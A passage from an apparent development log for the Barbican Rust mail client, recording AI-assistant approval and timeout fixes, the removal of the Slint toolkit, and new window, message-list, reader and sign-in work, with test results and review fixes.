  change a display setting, and remember. Rule previews use the same managed Sieve rendering
  as Settings. The card shows the actual diff and a change after review invalidates the write.
  Vacation cards show the reply and dates, audience, and any forwarding.
- Chat history stays in memory. Obsolete chat files are removed once and the log records the
  cleanup. Old unscoped memory can be deleted in Settings. New notes belong to the signed-in
  account and stay outside preferences sync and export. The approval card and Settings say
  that the assistant includes these notes with later chats. The user can view and delete them.
- Raw JMAP cards show the whole request. Sending, destruction and changes to mail routing or
  access ask even in Automatic. Assistant-open never sends a receipt automatically.
- Claude Code reuses its private working directory for a conversation. Closing or resetting
  the chat, switching accounts, and quitting remove the working directory and its exact
  transcript directory. If the project path cannot be identified safely, runs use transcript
  fallback with CLI session persistence off. Explicit executables require approval, and the
  loopback token is passed in the bridge environment. The merge of origin/main at 64a2952
  keeps the rule editor, WebView2 environment cleanup, and the original row id for assistant replies.
- Windows verification passed 2,031 unit tests and two integration tests. The default run
  skipped 21 tests. The new loopback fixture was run separately and passed. Alice's vacation
  reply was restored and the test message was deleted. Bob's rules were removed, including the
  concurrent change used to test stale approval. Automatic Bcc was refused, and opening the
  receipt-eligible fixture generated no receipt. The throwaway profile verified setting
  changes and memory deletion.
- The release build emitted zero warnings. All 12 chat and approval mockshot probes passed in
  light and dark from the delivered mdmail-ai2.exe. The window stayed in the background.
  The report and images are in review/img/v32-ai/round2. Claude verification used recorded
  streams, fake executables and an isolated home. No live provider or installed Claude CLI
  was used for this round.

### M12 follow-up — Automatic-mode approvals

- Remembering a note and adding any mail filter always require approval. The memory card
  shows the exact text to be saved, and later chats label it as notes saved for this account.
- Raw JMAP moves and folder hierarchy or role changes always ask, as does folder deletion.
  The classifier checks full objects and patch paths, compares method names without regard
  to case, and covers identity extensions such as ParticipantIdentity.
- Claude starts in the canonical directory used to locate its transcript. The bridge keeps
  64 peer slots with a 200 ms handshake deadline so 32 stalled handshakes leave room for
  the authenticated CLI.
- Merged origin/main at 72b2947 after the fixes. Both assistant memory and shared-mail
  Settings rows and actions are available on the merged branch.
- The Windows suite passed 2,069 unit tests and two integration tests, with 30 ignored by
  default. The separate loopback fixture passed on Alice and Bob. It reviewed and stored
  the exact approved memory text, declined a filter with Bob's Sieve script unchanged,
  refused both raw move forms and removed the test message and note.
- The release build emitted zero warnings. The verified mdmail-ai3.exe copy passed all 12
  light and dark chat and approval probes in the background. The mockshot report is in
  review/img/v32-ai/round3. Claude verification used a fake CLI and an isolated home.

## Slint removal

Done in the working tree (worktree `v10-no-slint`, not committed), then fixed after the Fable
review (below). No Slint is left in `src/`, `build.rs`, `Cargo.toml`, `Cargo.lock` or `ui/`; the
app has no GUI until U4 (accepted by the owner).

- **Removed:** the `slint` and `slint-build` dependencies, the UI compile in `build.rs` (the Windows
  icon and VERSIONINFO resource stay), all 17 `ui/*.slint` files, `slint::include_modules!` and
  every `slint::` use. The earlier, partial pass had also dropped `wry`, `tray-icon` and `gtk`
  (WebView host and tray existed only for the window); `windows` now names `Win32_Security`
  itself (Slint's tree used to enable it) and `Win32_System_Console`. `ui/barbican.svg` and
  `ui/settings-schema.json` stay; the line-icon paths and the folder-glyph map from the old
  `theme.slint` were saved to `ui/icons.json` for the new UI.
- **Startup (`main`)**: still `windows_subsystem = "windows"` (non-test builds), so no console
  opens, mailto: and update starts included. Order: take the instance mutex
  (`platform::first_instance`); the default profile installs an approved update when it is the
  only Barbican; a mailto: argument is handed to a running Barbican; opt-in automation
  (`BARBICAN_AUTOMATION=1`) serves (listener on its own thread, commands on the main thread,
  "timeout" after 10 s as before); otherwise "Barbican's new UI is not built yet." goes to the
  parent's console when there is one (`platform::attach_parent_console`) and it exits 0.
- **`src/ui_types.rs`** is plain Rust: `SettingRow`, `SettingTab`, `Raster` (Arc'd RGBA), a
  plain `Color` with Slint-compatible constructors, and `input::{Key, Modifier}` for replayed keys
  (`mailview::parse_key`). Generated row structs became plain structs in their modules
  (`mail::{Mail, Folder, Tag}`, `msgload::{ThreadMsg, Att, Header}`, `reader::{RxAction,
  RxBannerData}`, `attachments::AttCard`, `glance::{PRow, SenderPanel}`, `contacts::{NavRow,
  ContactRow, ContactDetail}`, `contacts_x::{CtLine, CtDupe}`, `files::{NavRow, FileRow}`,
  `files_view::Details`, `palette::PaletteRow`, `search_ui::{SuggestRow, SearchChip}`,
  `chips::{RChip, RSugg}`, `rte::RteState`, `ctxmenu::{CtxItem, DndAcct}`, `admin::AdminRow`,
  `dashboard::Dash*`, `cal_extra::{AgendaRow, TaskItem}`, `app::ChatLine`, `ThreadLine` in main).
- **New `src/app.rs`**: the session work that sat in main's window callbacks, without a window:
  form and SSO sign-in, `begin_session` (the non-UI half of the old `finish_login`; forgets the
  previous login's birthdays), start-up restore with backoff (`startup`, `restore_connect`,
  `retry_value`), add/switch account, `sign_out` (stops reminders, forgets notices on the last
  account, wipe, keyring, revoke; returns the status line), `session_ended` (the security page's
  sign-out hook, OLD main.rs:1106-1121), `watch_push` (push stream with backoff, callbacks for
  changes and a rejected sign-in), `check_new_mail`, the assistant chat (`expand_prompt`,
  `prompt_chips`, `display_chat`, `chat_ctx` with the own-account, non-shared rule, `chat_turn`
  with an `agent::Host`, history trim and per-account file) and `settings_page`.
- **Pattern in the modules:** every function that took the window, a `Weak`, a model, a Timer or
  the event loop was deleted; its logic was kept as blocking `fetch_*`/`*_plan`/`*_rows`
  functions that return data, or as state functions without the window. A blocking function
  never reads the view state (thread-local, empty on a worker): the UI thread builds what it
  needs and passes it in (`files::{DeleteOp, PasteOp, DuplicateOp, share_target,
  new_folder_plan}`, `contacts::{default_book_in, member_patch, keywords_with,
  rename/delete_keyword_update}`, `contacts_x::{merge_plan, load_directory + set_directory}`,
  `contacts::Fetched::has_principals`). Cross-thread notifications are callbacks run on the worker
  (`unified::Notify`, `trustbook::Finished`: the UI hops to its thread before reading view state;
  their workers read shared statics only) or a queue the UI polls (`avatars::take_arrived`).
  `#![allow(dead_code)]` sits on the crate until U2-U4 call it.
- **Window-free runners:** `reminders::Runner` (fetch job, `fetched`, `tick` that acknowledges and
  stores lastCheck, snooze, dismiss, `reminders::stop`); `notices` session (`begin_pull`/`pull`/
  `pulled`, `queue_events`/`queue_shares`, `next`, `shown` with its ack job, `forget_session`
  from `livesync::forget_all`).
- **Cut (glue, nothing to keep):** `main`'s `bind_actions` (all window callbacks), the window
  start-up (theme/prefs globals, crash-guard timing, window placement), `listsync.rs` (Slint model
  diffing), `pim.rs` (automation probes of the window), `capture.rs`, the window-driving
  automation commands (click, key, shot, burst, probe, resize, ui, cal-dump, ...), the tray and
  taskbar badge/attention, the WebView host (`mailview` keeps documents, sanitising, CSP,
  navigation policy and `parse_key`), keyboard routing in `shortcuts` (tables and `resolve`
  stay), drag and drop wiring, the palette/search/ctx-menu/dialog state machines, the composer's
  key/pointer/paint glue, the calendar view state and its render (range, lanes, glance and agenda
  builders stay), and `schedule_refresh` (which push type reloads what: Mailbox/Email/Thread ->
  folders and list, Email/EmailDelivery -> new-mail check, ContactCard/AddressBook,
  CalendarEvent/Calendar, FileNode, Identity, notices).
- **Behaviour changes to know:** `msgload::header_of` no longer computes the spam verdict;
  `mail::confirm_action` uses an Instant window instead of a Timer; `automation::{pick_files,
  save_file}` still fall back to the native rfd dialogs outside automation. (`avatars` decodes a
  BIMI SVG itself again, `svg_raster` via resvg; an undecodable one falls back to the favicon.)
- **Fable review, fixed** (each with a test unless noted): 1 blocking functions take their state
  (above); 2 sign-out forgets notices before the wipe, `livesync::forget_all` forgets the notices
  session; 3 `begin_session` forgets birthdays (no test: needs a client); 4 no upload or new
  folder in the Files Trash (`files_x::no_trash`); 5 `compose::set_draft_id(id, gen)` ignores a
  replaced composer's save; 6 `check_send` commits typed recipients (`Fields::typed`) and holds
  for undo (`hold_seconds`); 7 `app::session_ended`; 10 `reminders::Runner`, notices session;
  11 `app::chat_ctx`; 13 `windows_subsystem` back, no-GUI line to an attached parent console
  (no test: needs a console); 14 automation takes the instance mutex first, listener thread,
  10 s timeout (no test: binds a port); 15 BIMI SVG decode/fallback; 16 documented on
  `Notify`/`Finished` (above); 17 from index -1 -> no identity and no signature, `subaddr::use_tag`
  trims and sets the tag, `clear_tag`; 18 duplicate `server_settings::page` deleted (no test);
  19 `calendar::glance_today/glance_tasks` return None without calendars or outside the range,
  `calendar::rsvp_local` patches the loaded copy; 9 (part) `reader::{Step, Banner,
  set_banner_step}` public, with the stale-message guard; 24 `mailview::parse_key` and its two
  tests; 25 the `check_paths` sync step (a server delta through `jmap::apply_list_delta`
  equals a full reload) and a markdown read-back test for `gsearch::snippet_markdown`.
- **Tests:** before 1,274 `#[test]` declarations (last full run in M6: 1268 passed, 2 ignored, plus
  versioninfo); now 1,273. Removed 20, all Slint glue: `listsync` 13, `ui_types` 3 (wrapper
  identity, Slint key codes, wrapper use), `mailview` 2 (frame/preview handoff), `tplflow` 1
  (fill dialog state), `mail` 1 (`sync_diff_matches_full_rebuild`; its check now runs as the
  `check_paths` sync step). Added 19: `app` 5, `contacts` 3, `files` 2, `compose` 2, and one each
  in `ui_types`, `avatars`, `calendar`, `gsearch`, `notices`, `reader`, `reminders`. Adapted to
  `Vec` rows: mail, avatars, cal_extra `toggle_task_day`.
- **Checked:** `CARGO_TARGET_DIR=..\target-noslint cargo test`:
  `test result: ok. 1270 passed; 0 failed; 2 ignored; 0 measured; 0 filtered out` and
  `test result: ok. 1 passed; 0 failed; ...` (versioninfo); `cargo build --release` finished;
  `grep -ri slint src build.rs Cargo.toml Cargo.lock ui` finds nothing.
- **Not checked:** the exe was not started (its update/instance paths touch the real default
  profile); Linux build; many extracted functions have no caller yet and may need reshaping when
  U2/U3 use them.
- **What U2/U3 must rebuild** (OLD = main checkout at 52313ca): a window and event loop; the view
  state (open message, list, selection, calendar range, composer form via `compose::Fields`,
  palette/search/menu state); wiring every action to the extracted functions and `app.rs`; a
  UI-thread timer for debounces (server-setting writes, autosave `TICK`, push coalescing 700 ms,
  "press again" confirms, the `reminders::Runner` and notices ticks); the push dispatch above;
  the web view for mail/file pages (`mailview`, `current_page`) with its navigation hooks; tray,
  badge and taskbar attention; keyboard routing (replay with `parse_key`), drag and drop and the
  pane sizes (`dnd::load_panes`); theme/accessibility globals (`theme_is_dark`, `a11y`,
  `motion`); the automation commands that need a window; window placement (`winstate`). And
  these decisions, which lived in the window code (logic pieces that remain are named):
  - send / undo / draft lifecycle (OLD compose.rs:1029-1307): `check_send` -> hold
    `hold_seconds` with Undo -> submit; autosave via `autosave::begin_save` + `set_draft_id(id,
    gen)`; discard and close. Four rules inside it:
    - a server without delayed send: the app holds the message itself under a `local-<ms>` id
      and sends when the hold runs out unless Undo took it back (OLD compose.rs:1065-1091);
    - Undo puts the message back and sets `draft_id` to the id the cancelled submission restored
      (None for a `local-` hold), so the next save replaces that draft (OLD 1133-1166);
    - the save or discard of a composer that was replaced meanwhile is orphaned: its draft is
      not the new composer's and is destroyed or left, never adopted (OLD 1246-1272);
    - a discard asked for while a save runs waits behind it and then destroys the draft that
      save made (OLD 1275-1307).
  - reader safety: link policy and the navigation lock (OLD mailview.rs:1150-1169, 223, 1037;
    `mailview::nav_decision`); links off carried over to a reported message (OLD msgload.rs:362,
    reader.rs:838-845, 999, 891; `reader::phishing_reported`); the OPEN_SEQ guard that drops a
    late open (OLD msgload.rs:20, 168, 229; `reader::detach`, `is_showing`); the mark-as-read
    delay (OLD msgload.rs:300-324; `msgload::mark_delay`, `was_unseen`, `mark_seen`); the banner
    actions (OLD reader.rs:625-762; `reader::set_banner_step`).
  - dispatch tables: context menu (OLD ctxmenu.rs:150-1602), drop plans (OLD dnd.rs:53-244),
    settings side effects (OLD main.rs:1497-1677), the write-queue runner (OLD main.rs:1465-1494),
    search filters (OLD main.rs:2137-2175, 1285-1292), attachment open/save (OLD
    main.rs:2305-2353), toast actions through `notify::set_handler` (OLD desktop.rs:113, 304-342),
    calendar form validation (OLD cal_editor.rs:889-1034), task writes (OLD calendar.rs:1211-1325),
    sign-in follow-ups (OLD main.rs:2671-2727), start and exit steps (OLD main.rs:1006-1017,
    1348, 2378-2411).
  - files: thumbnail guards (enabled, image under 15 MB, one fetch per blob, failed blobs not
    asked again, another login's result not shown; OLD files_view.rs:725-791) and zip guards
    (one zip at a time, plan problems refused, cancel, the card always closes; OLD
    files_x.rs:547-614).
  - composer editor: plain-text mode allows only select-all/undo/redo/copy/cut/paste keys and
    commands, pastes text only and takes no dropped images; rich paste prefers image files, then
    HTML fragments, then a bitmap, then text, and text only inside a code block (OLD
    rte/mod.rs:470-509, 612, 730-732, 824).
  - recipient fields: Enter takes the highlighted suggestion or commits the text; Tab does the
    same and lets focus move on; "," or ";" after a valid address and Space after a bare valid
    address commit; a leading Space after a chip is eaten; Backspace in an empty input arms the
    last chip, a second removes it; Up/Down move in the open suggestions, Escape closes them;
    Ctrl keys pass through (OLD chips.rs:260-309).
  - window state: the normal bounds are captured only while not minimised or maximised, sane
    positions only, and saved with the maximised flag on close, hide and quit (OLD
    winstate.rs:202-245).
  - updates and quit: the first check 20 s after start then every `CHECK_EVERY`, Restart /
    Later (install next start) / Download, the banner modes (OLD desktop.rs:124-150, 459-485);
    quitting with an open composer saves the draft first, waits for any save, and after a failed
    or 15 s save asks to quit again within 60 s (OLD desktop.rs:156-186).
  - mailto: links that arrive before sign-in are kept (at most 5, oldest dropped) and opened one
    by one when a session is ready (OLD mailto.rs:95-153).
  - check for U2: `avatars::svg_raster` (avatars.rs:301) decodes with default usvg options when
    the UI polls; make sure it does not resolve `<image href>` to local files and that a large
    logo does not stall the UI thread (decode on a worker or bound the input).
  - check for U2: `platform::attach_parent_console` (platform/mod.rs:122) attaches the console
    but may not leave stdout valid for `println!`; reopen CONOUT$ or log instead if the line is
    lost.
- **History docs left as they are** (they still mention Slint): `CSHARP-LESSONS.md`,
  `docs/JANK-AUDIT.md`, `docs/UI-TOOLKIT-EVAL.md`, `INTERACTIONS.md`, `GAPS.md`,
  `PARITY-ROUND2.md`, `PORT-PLAN-DROPPED.md`, `docs/FEATURE-CUT.md`, `docs/AI-ASSISTANT-SPEC.md`,
  `docs/from-csharp/**` (incl. an archived `legacy-slint/theme.slint`), mockups, the U1 section
  above; `design/MOTION.md` got a note that its implementation sections describe removed code.
  `ROADMAP.md` and `spec/parity.csv` (not mine to edit) still mention it.

### AI assistant M6 fix — Stop/timeout writes and sign-out (v11-m6-fix)

- Both review findings were reproduced by tests on the unfixed code before the fix (an approved
  delete waiting in the transport reached the server after Stop but was reported "Stopped by the
  user."; four 100 ms timeouts left three workers in the transport at once; a login signed out
  mid-call still sent `Email/set`).
- Every tool request now goes through `Target::send` (`src/assistant/tools/mail.rs`): the login's
  own queue (one assistant request at a time per login; the wait ends with Stop/deadline), the live
  registry (`Mail::is_live`, `Arc::ptr_eq`, so a new sign-in under the same id is not the old
  login), then `Ctx::begin(write)`. `begin` and the runner's give-up share one lock: after Stop or
  the deadline no request starts, and a `/set` (or `create_tag`) already handed to the transport is
  reported as `OUTCOME_UNKNOWN` on Stop, or 5.2's timeout text on timeout. A change that timed out
  before sending anything gets `not_sent_text` ("so nothing was changed") instead of 5.2's "it has
  usually been done" (a deliberate deviation, as that text would be false). A call that finished
  after sending a change keeps its real result even if Stop raced it.
- Tool workers are bounded process-wide (`MAX_WORKERS` = 8); a call waits for a slot, and Stop or
  its deadline ends that wait. A stuck worker keeps its slot until its transport call returns.
- `Mail::logins` is now `Vec<Arc<Login>>`, read again before each request. `MailStore::sign_out` /
  `set_logins` change it; `Ctx::invalidate` makes the whole context (and its running workers)
  refuse further requests with `LOGGED_OUT`. `Login { .. }` literals became `Login::with_id`.
- Still open: `src/jmap.rs` (not this worker's file) cannot cancel a request already inside
  `Client::call` — its `maxConcurrentRequests` gate wait, OAuth renewal, the 429/503 retry sleep and
  the HTTP send. Those are what "outcome unknown" covers. Making them cancellable needs a
  cancel-aware `Client::call` in `jmap.rs`. M12 must call `MailStore::sign_out`/`set_logins` and
  `Ctx::invalidate` on logout/account changes. Not verified against a live server.
- Review follow-up: a call cut short after a change landed (the next chunk's `begin` refused
  after Stop, the deadline or a sign-out) answers `OUTCOME_UNKNOWN` (or 5.2's timeout text on
  the deadline), never "Failed: Stopped by the user."; `Wait::Done` carries the `wrote` flag, a
  write's answer gets no trailing checkpoint in `Target::send`, and a worker that dies after a
  change answers `OUTCOME_UNKNOWN`. `OUTCOME_UNKNOWN` now fits both a server request and
  `create_tag`'s settings write. `MailStore::set_logins` keeps the existing `Arc` of a login whose
  id, base and username are unchanged, so adding an account does not stop a call on another
  login. (A re-sign-in with the same base and user is therefore kept as the old login; sign out
  first if the client must be replaced.)
- For M12: call `Ctx::invalidate` (and `sign_out`) before tearing a client down; `is_live` and
  the dispatch in `send` are not atomic, so a request already past `is_live` can still go out on
  it. A login stuck in a transport call holds its queue, so tools that walk every login
  (`list_folders`, `search_mail` without an account) time out on it until it returns; that is
  not a regression (they waited on the same blocking client before).
- Full offline `cargo test` in `target-m6fix`:
  - `test result: ok. 1281 passed; 0 failed; 2 ignored; 0 measured; 0 filtered out; finished in 3.83s`
  - `test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 4.31s`

## U4a — the window shell on mdshared-ui (v12-u4a)

Built: `src/ui/` on `mdshared-ui` (git dep, rev 30f3dcd, feature `host`; `mdshared-app` and a
pinned `winit =0.30.13` beside it). `main` now always opens the window (`ui::run`); the
automation listener (`automation::listen`) no longer answers on its own thread but posts each line
to the UI thread (`ui::post`, `Msg::Automation`) and waits up to 10 s.
* `window.rs`: the `host::App` — undecorated window, title row (mark, search `FramedField` hit-tested
  before `Target::Title` with `chrome::DRAG_MIN` kept, caption buttons, Mica), rail, sidebar (account
  head + `menu_button`-style menu with radio accounts, Compose, folder tree, fold button), icon strip,
  splitters, F6 groups (`focus.add_in_group`/`next_group`), light/dark, automation commands.
* `folder_tree.rs`: `mail::folder_rows()` -> `outline::Outline<Key>` (system folders as roots,
  user folders under "Folders", tags under "Tags"); folded parents show the subtree's unread.
* `layout.rs`: every rect from one `Metrics` (`metrics.rs`); splitters (sidebar `collapses_to` 48 px
  strip), saved with the window place in `config_dir()/shell.json` (profile-local, not settings).
* `timers.rs`: named UI-thread timers (`barbican.push` 700 ms coalesce, `save-layout`, `search`,
  `server-write`, `autosave`, `reminders`, `notices`); only push and save-layout are armed so far.
* `post.rs`: worker -> UI outbox (bounded 256, oldest dropped, buffered until the proxy attaches).
* `demo.rs`: `BARBICAN_DEMO=1` only with `BARBICAN_AUTOMATION=1` and a non-default profile:
  3 accounts, nested folders, ~6000 deterministic messages fed through `mail::install_mailboxes` /
  `mail::list_landed_local` (the same BOXES/LIST state the real path fills). No network, no vault.
* Real path: `app::startup` -> `restore_connect` -> `begin_session` -> `fetch_mailboxes` on a worker,
  then the tree. No session: a labelled sign-in placeholder.

Decisions: the toolkit's `window_state` replaces `src/winstate.rs` for the window place (the old
file is untouched and now unused by the window). Screenshots are written from the painter's bitmap
inside `draw`, opaque (the Mica key in the alpha is dropped).

Placeholders (U4b and later): message list and reader panes (labelled, show counts), sign-in
screen, account switching on the real path (demo only), Add/Manage accounts, Unified inbox, Sign
out, Compose, Calendar/Contacts/Files/Notifications/Settings views ("not built yet"); the `theme`
automation command does not persist. Nested tags are shown flat.

Not verified: the real restore path against a server (no live servers allowed), push refresh
end to end, IME in the search field, placement across monitors/DPI changes, Linux.
Checked: `cargo test` (1314 passed, 2 ignored + 1 passed), `cargo build --release`, no warnings;
screenshots light/dark/folded/menu in `barbican-wt\u4a-shots\`.

U4b needs: list rows from `mail::list_rows`/`Mail` in the list pane (the `open` folder and
`mail::list_counts` are there), paging via `demo::page` / `fetch_list`, `Timer::Search` wired to
the search field's `Edited`, the reader (WebView is U5), the sign-in screen.

Background windows (owner rule): in automation mode the window never takes focus or comes to the
front. `ui/background.rs` marks it `WS_EX_NOACTIVATE` and sends it to the bottom of the z-order in
`start` (before the host shows it) and puts the mark back after every event (winit rewrites the
extended style). It also skips maximize/minimize, title double-click and a saved maximized
state, since `ShowWindow` activates. Screenshots come from the drawn frame, so they still work.
Checked: the foreground window was the same before, during (polled for 4 s) and after launch and
commands, `WS_EX_NOACTIVATE` set (`u4a-tools/fgcheck.ps1`). Not run: a control with the old exe,
because it would have taken the owner's focus.
Toolkit asks: `overlay::Bubble` placed to the side of an anchor (the strip's tips are placed by
hand); a smaller `Badge::Count` size for the strip/rail corner badges (drawn by hand at 10 px);
an `active(false)` / background option on `host::Config` (winit's `with_active(false)`: shown with
`SW_SHOWNOACTIVATE`), so the app need not set the window's style behind winit's back.

## U4b — message list, reader, search, sign-in (v13-u4b)

Built (in `src/ui/`):
* `list.rs`: the message list on `sections` + `select::Selection`. Rows come from
  `mail::list_rows`, grouped under their date headings (`Mail::header`: Today, Yesterday, a
  weekday, a month), and the headings stick. The row height is the density setting
  (`mail::row_height`). A row shows the unread dot, bold text while unread, the avatar tile,
  attachment and star marks, the conversation-size pill, the preview, tag dots and the code chip.
  Keys: Up/Down/Home/End/PageUp/PageDown, Shift to extend, Ctrl+A. Mouse: click, Ctrl-click,
  Shift-click. `rebuild` keeps the top row and its offset and the selection by message id
  (paging, sync, marks); `replace` starts a new list at the top. The next page is asked for
  within 15 rows of the end (`demo::page` / `demo::search_page`, or `mail::fetch_more`), then
  `append_rows`.
* `reader_pane.rs`, read-only:
  * The header: subject, star, the sender's tile, name and address, the date, To and Cc (your
    own addresses show as "me").
  * The plain-text body in `seltext` inside a `scrollarea` (select, Ctrl+C/Ctrl+A, wheel and
    keys scroll). An HTML-only message shows `html_to_text` under the note "The HTML view comes in
    U5".
  * Attachment cards: name, size, a glyph for the type. They do not open.
  * The toolbar at the top or under the subject. Only Back, Newer and Older work; the other
    buttons say "comes in U5".
  * `OpenGuard` is the OPEN_SEQ rule: a load that lands for an earlier open, or for another
    message, is dropped.
  * `mark_plan`/`PendingMark` follow `markAsReadDelay`: 0 marks at once (the row locally, the
    server on a worker), N ms marks only if the message is still open (`Timer::MarkRead`), -1
    never; a message that is already read is not marked again.
* `signin.rs`: the form from the mockup:
  * fields: email, server (empty means the email's domain, with a "found from your email
    domain" line), password with a show/hide button, and the authenticator code behind its link;
  * Remember me, Sign in, and Sign in with single sign-on;
  * the real path runs `app::sign_in_form`/`sign_in_sso` on a worker, then `begin_session`,
    `fetch_mailboxes` and `session_up`. The demo accepts the password "demo";
  * a failure keeps what was typed but clears the one-time code. Tests use a fake transport.
  * "Sign in with an access token" is left out: there is no token sign-in to call.
  * Sign out in the account menu now works (`app::sign_out` on the real path; the form in the
    demo).
* `window.rs`:
  * Search: the field's `Edited` arms `Timer::Search` (300 ms debounce), then
    `folder_filter_for` runs and the results replace the list. Enter runs the search now and
    records it in the history (not in the demo). Escape clears it and the folder's list comes
    back. Opening a folder ends the search.
  * Reading pane setting (`mailLayout`; `focus` means off): with the pane off, the list takes the
    whole content, and Enter or a double click opens the message in its place; Esc, Back or
    Backspace returns. "Bottom" is cut.
  * Toolbar position (`toolbarPosition`): top or below-subject.
  * New automation commands: `select N|ID`, `open N|ID`, `scroll-list DY`, `back`, `search
    TEXT`, `pane right|off`, `toolbar top|below-subject`, `signin`, `long BYTES` (all demo-safe).
    `shell` reports the list, reader and sign-in state.
* `demo.rs`: message bodies (every sixth is HTML only), Cc lines, 1-3 attachments, a search over
  all of an account's folders, and a long message for the timing.

U4a review fixes:
1. Fixed: demo asked for but not allowed now exits with an error (`main::start_decision`, tested)
   and never falls back to the real profile.
2. Fixed: a second start on the same profile (`first_of_profile` false, not automation) prints
   "already running" and exits. The running window is not raised: there is no IPC for that.
3. Fixed: `screenshot` accepts only an absolute `.png` with no `..`, under `config_dir()` or
   `BARBICAN_SHOTS_DIR` (`shot::allowed_path`, tested).
4. Fixed: in background mode a title press does not call `drag_window`.
5. Fixed: `background::keep` sends the window to HWND_BOTTOM again whenever it had to put the
   mark back.
6. Fixed: every worker result (folders, list, page, sync, reload, message, push rejection) is
   checked with `is_live`, which compares the client by `Arc::ptr_eq`. `sign_in_needed` calls
   `mail::forget_list`.
7. Fixed in its minimal form: a rejected push clears `shared` (only if it is the same client),
   cancels `Timer::Push`, forgets the list and resets the view. It does not go through
   `app::sign_out`, because that wipes the account's local data on what may be a revoked token.
8. Fixed: a push runs `sync_list` (`start_sync`, then delta or `reload_list`) without reveal or
   reset, so the place and the selection stay.
9. Partly fixed: pointer hover on rows, the tree, rail, captions, the reader toolbar and the
   sign-in parts redraws only those rects. Scrolling the list, reader or tree redraws only that
   pane. `draw` skips panes outside the damage. State changes still call `request_redraw_all`.
10. Fixed: focus stops are declared in `after()`, after every event, timer and message, and no
    longer in `draw`. List and Reader are declared only where they are drawn; the sign-in form
    has its own group.
11. Fixed:
    * `layout::save` writes a temp file and renames it (tested);
    * the menu uses `cx.high_contrast()`;
    * a pending screenshot gets an error after 5 s (`Timer::Shot`);
    * `update-check` is refused in demo mode.

Checked: `cargo test` (1335 passed, 2 ignored + 1 passed); `cargo build --release`, no warnings.
New tests cover list grouping, sticky headings, keys, clicks, page-append anchoring and
near-end paging; the search debounce and search steps; the open-sequence guard; the mark-read
delay; HTML text; the sign-in model with a fake transport; the demo bodies and search; the
screenshot path check; the start decision; and the atomic layout save.

Screenshots: `barbican-wt\u4b-shots\`, demo, background window, foreground unchanged on every
run (`u4b-tools\shots.ps1`):
* list-reader-light, list-reader-dark, list-multi-dark;
* pane-off-list, pane-off-open;
* search-results;
* signin-light, signin-error, signin-dark;
* toolbar-below-subject, long-1mb.

Long mail: a 1 MB plain-text body takes 265 ms for its first frame in a release build (cold
shaping, its lines and the paint). It takes 36 ms when opened again (the shaping is cached),
and 0.9 ms for a later frame (the lines are kept until the width or the text changes).

Not verified:
* the real sign-in, restore, push sync, fetch and mark against a server (no live servers);
* SSO in the browser;
* IME in the sign-in fields;
* `markAsReadDelay` other than the default 0 in the app (unit-tested only);
* a real mouse wheel or drag selection (automation has no wheel or drag command);
* Linux.

Toolkit asks:
* `sections`: append rows to a group without rebuilding everything (today every page means a
  full rebuild);
* `seltext`: virtualised lines or a draw that takes the kept lines, because a 1 MB body costs
  about 265 ms the first time;
* `FramedField::on_event` routes keys only with a drawn rect; it should take keys before the
  first draw;
* a caret blink for fields drawn outside `Cx` (`signin` uses a steady caret).

Placeholders: the reader's actions, the HTML view, opening and saving attachments, the
conversation strip, local updates of the folder unread counts after a mark, Add/Manage accounts
and switching between saved accounts.

U5 needs:
* the WebView for HTML (`prepare_message_body` is already used in `msgload`), shown where the
  text body is now;
* the toolbar actions (`Tool` and the selection's ids are there) and the attachment actions;
* the remote-content and phishing banners;
* the thread view (`msgload::fetch_for_open` with `want_thread`).

### U4b review fixes

1. Fixed: with Server empty the form probes `https://<domain>/.well-known/jmap` WITHOUT credentials
   (`jmap::probe`: 200 or 401 = a JMAP server), shows the host in the Server field ("Found ..."),
   and only then sends the password. The hint says "Will try <domain> (no password sent yet)"
   until probed. DNS SRV `_jmap._tcp` is NOT done: the code has no resolver and none was added.
2. Fixed: `signin::check_secure` refuses `http://` (and other schemes) unless the host is
   localhost, 127.x or ::1, in `submit` and `sso`. `jmap::normalize_base` still allows http for
   restored sessions.
3. Fixed: single sign-on shows Cancel in place of its button; it calls `app::cancel_pending`
   (generation bump), which also ends `oauth::sign_in`'s wait, and `signin.cancel()`. A worker's
   answer for an older generation is dropped.
4. Fixed: `app::end_session_keep_data()` (gen bump, `admin::bind_session(None)`,
   `livesync::forget_all`, `settings_sync::stop` (no flush), `unified::clear`) on a rejected push.
5. Fixed: the sign-in hop no longer returns on `!signed_out()`: it brings the session up when its
   generation is current, and lets the session go (`drop_orphan`) when it is not.
6. Fixed: the mark as read (now or timed) starts only once the body landed Ok and is still open;
   a failed `mark_seen` puts the row back to unread (`mail::mark_unread_local`) and says so.
7. Fixed: keyboard moves arm `Timer::Open` (120 ms debounce); Enter, click, Newer/Older open at
   once. Opens use `msgload::fetch_plain` (cache or raw body; no inline images, no HTML prep, and
   nothing half-made is cached). U5 must go back to `fetch_for_open` for the HTML view.
8. Fixed: the input method is only for Email, Server and Search (never Password or Code).
9. Fixed: sign-out runs on a worker (`signing_out` guards a second press), hops back with status.
10. Fixed: paging uses `MessageList::append_with` (rows taken with `mem::take`, no clone, no id
    map, selection and place untouched); `rebuild` stays for reloads.
11. Fixed: `Attempt` Debug hides password and code; `shot::allowed_path` resolves the existing
    parent (links) before the prefix check; "Try again" link on the form after a restore that
    only could not reach the server (`restore_worker`, shared with start-up).
Left for later: `login.txt` (plain file, still read for the form), the second-instance message on
non-Windows, scrollbar thumb dragging.
Checked: `cargo test` (1342 passed, 2 ignored + 1 passed); `cargo build --release`, no warnings;
screenshot `u4b-shots\signin-probe.png` (demo, background window, foreground unchanged).
Not checked: the probe and sign-in against a real server, SSO cancel in a real browser, the
sign-out worker against a real keychain, Try again offline (none of these may run here).

### U4b re-review fixes

1. Fixed: each sign-in attempt has a number (`SignIn::attempt`); its answers land through `landed_for`/`resolved_for` while it is the current one, whatever the session generation did. The generation only decides whether a session comes up; an orphan is let go by `drop_orphan` -> `app::stop_session_services` (no generation bump). The early return after the probe now lands "Sign-in cancelled." too.
2. Fixed: `window::sign_in` passes its generation through `app::sign_in_sso` to `oauth::sign_in`, checked before the metadata is used, before `open_browser` and in the wait loop.
3. Fixed: `check_secure` normalizes like the client (`jmap::normalize_base`, which now adds https:// unless the text starts with http:// or https://, any case), parses with `Url`, rejects a scheme anywhere but in front, and accepts https or loopback http only (`jmap::secure_or_loopback`). An email domain with `: / \ @ ? #` gives no server.
4. Fixed: the probe needs a 401 with WWW-Authenticate naming Basic or Bearer, or a 200 JSON with `capabilities["urn:ietf:params:jmap:core"]`.
